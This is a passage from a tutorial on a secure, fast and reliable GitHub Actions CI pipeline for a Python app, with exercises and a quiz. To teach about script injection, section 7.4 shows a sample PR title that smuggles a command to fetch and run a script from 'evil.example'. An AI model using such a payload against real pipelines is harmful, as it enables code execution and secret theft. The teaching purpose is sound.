| `HEALTHCHECK` | Lets Docker and orchestrators know whether the app is alive. It uses Python's `urllib` because the slim image has no curl. |
| uv pinned to `0.13.7` | The same version as CI. |
| `.dockerignore` | Keeps `.venv` (a *Windows* virtualenv would break a Linux image!), `.git` and **`.env` (secrets!)** out of the build. |

> **Senior note:** for full reproducibility you can pin base images by digest, for example `python:3.14-slim@sha256:…`, and let Dependabot update the digest. Tags are used here for readability.

### 6.4 `.github/dependabot.yml`

Pinning (SHAs, lockfile) gives **reproducibility**, but pinned versions go **stale**, and stale versions eventually have known vulnerabilities. Dependabot gives you both: everything stays pinned, **and** every week a PR proposes updates, each of which goes through the full CI pipeline. You merge the green ones.

- **Three ecosystems**: `github-actions` (updates the SHAs *and* the `# v7.0.1` comments), `uv` (updates `uv.lock`), and `docker` (base images).
- **`groups`**: one PR for many related bumps instead of a flood of PRs.
- **`cooldown: default-days: 7`**: wait a week after a release before proposing it. Malicious or broken releases are often discovered and pulled within days, so let other people find the problem first.
- **Limitation:** Dependabot doesn't know about `UV_VERSION`/`PIP_AUDIT_VERSION` in the workflow, or `uv:0.13.7` in the Dockerfile's `COPY --from`. Bump those by hand, together.

---

## Part 7: Security best practices

CI is an attractive target for attackers. It runs code from many people, it holds credentials, and it builds what you ship.

### 7.1 Pin actions to a full commit SHA

```yaml
uses: actions/checkout@v7                                        # ❌ a tag: can be moved
uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1  ✅ immutable
```

A tag like `v7` is just a label pointing to a commit, and **whoever controls the repo, including an attacker who compromised it, can move the label**.

**This really happened.** In March 2025 the popular `tj-actions/changed-files` action, used by more than 20,000 repositories, was compromised. The attacker re-pointed its version tags at malicious code that printed CI secrets into build logs. Every workflow using `@v45` ran it automatically on its next run. Workflows pinned to a SHA were unaffected.

A SHA is a fingerprint of exact content and can't be re-pointed. The `# v7.0.1` comment keeps it readable, and Dependabot updates both.

**How the SHAs in this project were found and checked:**

```bash
git ls-remote --tags https://github.com/actions/checkout | grep v7.0.1
# 3d3c42e5aac5ba805825da76410c181273ba90b1   refs/tags/v7.0.1
```

Gotcha: an *annotated* tag shows two lines, one for the tag object and one ending in `^{}`. Use the `^{}` one, which is the actual commit. Note also that `setup-uv` no longer publishes floating major tags such as `v10`, so pinning to an exact version or SHA is the only option there.

### 7.2 Least-privilege `permissions`

See [5.3](#53-permissions-least-privilege). Start from `contents: read` and grant more only to the specific job that needs it.

### 7.3 Don't leave credentials on disk

See `persist-credentials: false` in [5.6](#56-job-quality-lint-and-type-check).

### 7.4 Never put expressions inside `run:` (script injection)

```yaml
# ❌ DANGEROUS
- run: echo "Checking PR: ${{ github.event.pull_request.title }}"
```

Anyone who opens a PR controls its title. Suppose the title is:

```
"; curl https://evil.example/steal.sh | bash; echo "
```

GitHub pastes the title into the script **before bash runs it**, so bash executes the attacker's command inside *your* CI.

```yaml
# ✅ SAFE
- env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: echo "Checking PR: $PR_TITLE"
```

Now the title is *data in a variable*, and bash never interprets it as code. This pipeline follows the rule even for harmless values (`RESULTS`, `PIP_AUDIT_VERSION`), because habits matter more than case-by-case judgement. While this pipeline was being built, the security linter zizmor flagged the one place it had been missed (`${{ env.PIP_AUDIT_VERSION }}`), and it was fixed.

### 7.5 Use `pull_request`, not `pull_request_target`

- **`pull_request`** from a fork runs the fork's code with a **read-only token and no secrets**. That's safe.
- **`pull_request_target`** runs with **your repo's secrets and a write token**. Checking out a fork's code there hands strangers your keys; this is known as a "pwn request". `actions/checkout` v7 now **refuses** to do it unless you set `allow-unsafe-pr-checkout: true`.

Rule: avoid `pull_request_target` unless you deeply understand it.

### 7.6 Secrets

This CI needs **no secrets**, which is ideal. When you do need one:
- store it under *Settings → Secrets and variables → Actions*;
- pass it through `env:`, as in 7.4: `env: { API_KEY: ${{ secrets.API_KEY }} }`;
- GitHub masks secrets in logs, but never print them deliberately;
- for cloud providers, prefer **OIDC** (short-lived tokens) over stored long-lived keys.

### 7.7 Lint your workflows

Two free tools were used to check this pipeline, and both report **zero findings**:

```bash
uvx --with shellcheck-py --from actionlint-py actionlint   # correctness + bugs in run: scripts
uvx zizmor .github/                                        # security audit of workflows
```

---

## Part 8: Speed best practices

| Technique | Where | Effect |
|---|---|---|
| Parallel jobs | `quality`, `test`, `audit` | Wall time ≈ the slowest job, not the sum |
| Matrix in parallel | `test` | 4 Python versions in the time of 1 |
| Package cache | `setup-uv` `enable-cache` | Installs take seconds when `uv.lock` is unchanged |
| Layer cache | `cache-from/to: type=gha` | Docker skips the dependency layer when the lockfile is unchanged |
| Cancel superseded runs | `concurrency` | Only the latest PR commit runs |
| Cheap checks first, Docker last | `needs:` | Don't spend minutes building broken code |
| Timeouts | `timeout-minutes` | A hung job costs 10 minutes, not 6 hours |

**Cache vs artifact:** a cache is a *speed-up* that may disappear at any time; your pipeline must still work without it. An artifact is an *output* you want to keep or look at.

**Techniques for later:**
- **Path filters** (`paths-ignore: ["**.md"]`) skip CI for docs-only changes. Careful: if the workflow doesn't run at all, the required check never reports and the PR waits forever. Filter *inside* jobs instead, or understand the trade-off first.
- **pytest-xdist** (`pytest -n auto`) runs tests in parallel when the suite gets slow.

Expect the first run to take about 3–5 minutes (cold caches) and later runs about 2 minutes.

---

## Part 9: Reliability best practices

- **Determinism:** the lockfile with `--locked`, pinned uv, pinned runner OS, pinned actions, explicit Python versions.
- **Isolation:** fresh state for every test ([6.2](#62-testsconftestpy-test-isolation)).
- **No real network in unit tests:** don't call real external APIs. Use fakes or mocks, or local service containers (see [Part 13](#part-13-where-to-go-next)).
- **Treat flaky tests as bugs.** Quarantine and fix them. "Just re-run until it's green" must never become the policy.
- **Warnings are errors** ([6.1](#61-pyprojecttoml-where-the-rules-live)).
- **Strict flags everywhere** (`--strict-markers`, `--strict-config`, pip-audit `--strict`), so a typo can never silently switch a check off.

---

## Part 10: Putting it on GitHub, step by step

**Step 1: create an empty repository** on github.com. Don't add a README or `.gitignore` there; we already have them.

**Step 2: push this folder.** From `C:\Users\User\CI`:

```bash
git init -b main
git add .
git status            # check: no .venv/, no .env. .gitignore keeps them out
git commit -m "Add FastAPI app with CI pipeline"
git remote add origin https://github.com/<your-username>/<repo-name>.git
git push -u origin main
```

**Step 3: watch it run.** Open the **Actions** tab, then the "CI" run. You'll see the job graph from Part 4. Click any job to see the logs of each step.

**Step 4: protect `main`.** Go to *Settings → Rules → Rulesets → New branch ruleset*:
- Name: `Protect main`; Enforcement: **Active**; Target: **default branch**
- ✅ **Require a pull request before merging**
- ✅ **Require status checks to pass**, then *Add checks*, then type **`CI passed`** (it appears after it has run at least once)
- ✅ Optionally **Require branches to be up to date before merging**
- ✅ **Block force pushes**

> Branch protection and rulesets are free on **public** repos. On **private** repos they need a paid plan (Pro or Team).

**Step 5: your first PR.**

```bash
git switch -c feature/my-change
# …edit code…
uv run ruff format . ; uv run ruff check . ; uv run mypy ; uv run pytest
git add -A
git commit -m "Describe the change"
git push -u origin feature/my-change
```

Open the PR on GitHub. The checks appear, and the **Merge** button stays blocked until `CI passed` is ✅.

**Step 6: Dependabot.** Within a week, update PRs start arriving. Also enable **Dependabot alerts** under *Settings → Code security*.

---

## Part 11: Debugging a red build

### The process

1. **Which job?** Look at the PR's checks list or the run's graph.
2. **Which step?** It has the red ❌; expand it.
3. **Read the *first* error, not the last.** Later errors are often consequences of the first.
4. **Reproduce locally with the same command.** This is why the golden rule in 3.2 matters.
5. **"Passes locally, fails in CI"?** Go through the usual differences:
   - **Uncommitted file.** Run `git status`. This is the most common cause by far.
   - **Python version.** Try `uv run --python 3.12 pytest`.
   - **OS.** Linux is case-sensitive (`import App` ≠ `app`), and paths and line endings differ from Windows.
   - **Clean state.** CI has no leftover files, no `.env`, and none of your environment variables.
   - **Test order or shared state** (see 6.2).
   - **Timezone.** Runners use UTC.

**Tools:**
- **Re-run failed jobs**, from the run page.
- **Debug logging**: re-run with *"Enable debug logging"* ticked, or set the repository variable `ACTIONS_STEP_DEBUG` to `true`.
- **Artifacts**: download `test-reports-py3.12` and similar from the run's summary page.
- **[`act`](https://github.com/nektos/act)** runs workflows locally in Docker. It's an approximation, but handy.

### Common failures

| What the log says | Cause | Fix |
|---|---|---|
| `The lockfile at uv.lock needs to be updated` | You changed `pyproject.toml` without re-locking | `uv lock`, then commit `uv.lock` |
| `Would reformat: app/...` | Code isn't formatted | `uv run ruff format .` |
| `F401 ... imported but unused` | Leftover import | Delete it, or run `uv run ruff check --fix .` |
| mypy: `Incompatible return value type (got "Item \| None" …)` | `None` isn't handled | Handle the `None` case |
| `FAIL Required test coverage of 90% not reached` | New code without tests | Write tests for the "Missing" lines |
| `ModuleNotFoundError` only in CI | A package installed by hand, not declared | `uv add <package>` |
| Fails only on Python 3.12 | Used a newer Python feature | Use compatible code, or raise `requires-python` |
| `Found N known vulnerabilities` | A CVE in a dependency | `uv lock --upgrade-package <name>` |
| Smoke test timed out | The container started but the app didn't | Read the "Show container logs" step |
| Job cancelled after its timeout | Something hung (network call, deadlock) | Investigate. The timeout just saved you 6 hours |
| PR stuck: "Expected — waiting for status" | The workflow never ran (YAML error, path filter, disabled) | Look in the Actions tab; YAML errors show there |

---

## Part 12: Exercises: break it on purpose

The fastest way to *really* understand CI is to watch it catch your mistakes. Do each exercise on a branch: push, open a PR, **predict which job will fail before you look**, read the log, then fix it.

1. **Formatting.** Add `x   =   1` to `app/main.py`.
   *Expected:* `quality` fails at "Check formatting", and the `--diff` shows the fix. Fix with `uv run ruff format .`.

2. **Type error.** In `get_item`, delete the `if item is None:` check and just `return store.get(item_id)`.
   *Expected:* mypy reports `Incompatible return value type (got "Item | None", expected "Item")`. That's a production crash caught without running anything.

3. **Behaviour bug.** Change the `404` in `get_item` to `400`.
   *Expected:* tests fail on **all four** Python versions. Note how `fail-fast: false` lets you see that.

4. **Coverage drop.** Add a new endpoint with a few `if`/`else` branches and no tests.
   *Expected:* coverage falls below 90%. Read the "Missing" column.

5. **Lockfile drift.** Add `"requests>=2.0"` to `dependencies` in `pyproject.toml` **by hand**, without running `uv lock`.
   *Expected:* every job fails at `uv sync --locked`.

6. **A Python-version-specific bug.** Add `from warnings import deprecated` (3.13+ only) to `app/main.py`.
   *Expected:* mypy catches it, because it targets 3.12. Even if it didn't, `Test (Python 3.12)` would fail on import. That's two layers of defence.

7. **Tests pass, image broken.** In the `Dockerfile`, change `app.main:app` to `app.mian:app`.
   *Expected:* `quality` ✅ and `test` ✅, but `docker` ❌ at the smoke test, with the import error in the container logs. **This is why smoke tests exist.**

8. **Root container.** Delete `USER app` from the Dockerfile.
   *Expected:* "Verify the container does not run as root" fails.

9. **Concurrency.** Push two commits to a PR within a few seconds.
   *Expected:* the first run shows as **cancelled**.

10. **Injection lab (local only, don't merge).** Add a step with `run: echo "${{ github.event.pull_request.title }}"` and run `uvx zizmor .github/`.
    *Expected:* a `template-injection` finding. Fix it with the `env:` pattern from 7.4.

---

## Part 13: Where to go next

- **CD: publishing the image.** Add a *separate* workflow that runs on pushes to `main` or on version tags. Give it `permissions: packages: write`, log in to GitHub Container Registry (`ghcr.io`) with the `GITHUB_TOKEN`, generate tags (commit SHA, semver) with `docker/metadata-action`, and build with `push: true`. Then deploy via a GitHub **Environment** with *required reviewers*, so production deploys need an approval. Pin every action to a SHA, as here.

- **A real database in tests** with *service containers*. GitHub starts the container next to your job:

  ```yaml
  test:
    services:
      postgres:
        image: postgres:18
        env:
          POSTGRES_PASSWORD: postgres
          POSTGRES_DB: test
        ports: ["5432:5432"]
        options: >-
          --health-cmd "pg_isready -U postgres"
          --health-interval 5s --health-timeout 5s --health-retries 10
    env:
      DATABASE_URL: postgresql://postgres:postgres@localhost:5432/test
  ```

- **Image vulnerability scanning** (Trivy, Grype). pip-audit checks your *Python* packages; these also check the *OS* packages inside the image.
- **pre-commit hooks**: run ruff automatically before each local commit, so problems are caught even earlier ("shift left").
- **Reusable workflows** (`on: workflow_call`): once you have ten repos with the same pipeline, define it once and call it from each.
- **Merge queue**: for busy repos, GitHub tests PRs *in the order they'll be merged*.
- **OIDC to AWS, GCP or Azure**: deploy without storing any cloud keys in GitHub.
- **SBOM and provenance**: `build-push-action` can attach a software bill of materials and build attestations to images.
- **Coverage on PRs**: services such as Codecov comment on the PR with the coverage *diff*.

---

## Part 14: Self-check: can you explain these?

If you can answer each in two or three sentences, you understand CI at a professional level. Try before opening the answers.

1. Why is the first step of every job "check out the code"?
2. What's the difference between the versions in `pyproject.toml` and those in `uv.lock`?
3. What does `--locked` add to `uv sync`?
4. How does GitHub know a step failed?
5. Why does `docker` wait for `test`, but `audit` doesn't wait for anything?
6. What does `fail-fast: false` change, and why do we want it?
7. What's the difference between a cache and an artifact?
8. Why does the upload step use `if: ${{ !cancelled() }}`?
9. Why pin `actions/checkout` to a SHA instead of `@v7`?
10. Why is `${{ }}` inside `run:` dangerous, and what's the fix?
11. Why does `ci-success` exist, and why does it need `if: always()`?
12. How can all the tests pass while the container doesn't start, and which job catches it?
13. What does `concurrency` cancel, and why not on `main`?
14. Why did we choose pip-audit over `uv audit`?

<details>
<summary><b>Answers</b></summary>

1. Every job starts on a brand-new VM that has nothing on it, so the code must be cloned first.
2. `pyproject.toml` holds *ranges* for your direct dependencies. `uv.lock` holds the *exact* version and hash of every package, including transitive ones, so every install is identical.
3. It fails if `uv.lock` is out of date with `pyproject.toml`, which catches "changed dependencies but didn't re-lock or commit the lockfile".
4. By the exit code of the step's command: `0` means success, anything else means failure.
5. Building an image from code that's already known to be broken wastes time and muddies the signal. The audit doesn't depend on code quality, so it runs in parallel to save time.
6. By default, one failing matrix job cancels the rest. With `false` you see *all* results, so you can tell "fails on 3.12 only" from "fails everywhere".
7. A cache is an optional speed-up that may vanish, keyed on its inputs. An artifact is an output you keep, download or pass between jobs.
8. A normal step only runs if everything before it succeeded, but the reports are needed most when the tests *failed*. `!cancelled()` runs in both cases, except when the run was cancelled.
9. Tags can be moved to point at different (possibly malicious) code, as in the 2025 tj-actions incident. A SHA identifies exact, unchangeable content.
10. GitHub pastes the value into the script as text before bash runs it, so attacker-controlled text (a PR title, a branch name) becomes code. The fix is to pass it through `env:` and use `$VAR`.
11. It gives branch protection one stable check name, however the matrix changes. Without `if: always()` it would be *skipped* when something failed, and GitHub treats skipped required checks as passing.
12. Tests run the app in-process via `TestClient`; they never use the Dockerfile, the image or the real server. The `docker` job's smoke test catches it.
13. It cancels an older, still-running run for the same PR when a newer commit arrives. On `main` every commit deserves a full result, so you know exactly which commit broke things.
14. `uv audit` reports itself as experimental and "may change without warning". Experimental tools don't belong on the critical path of a required check.

</details>
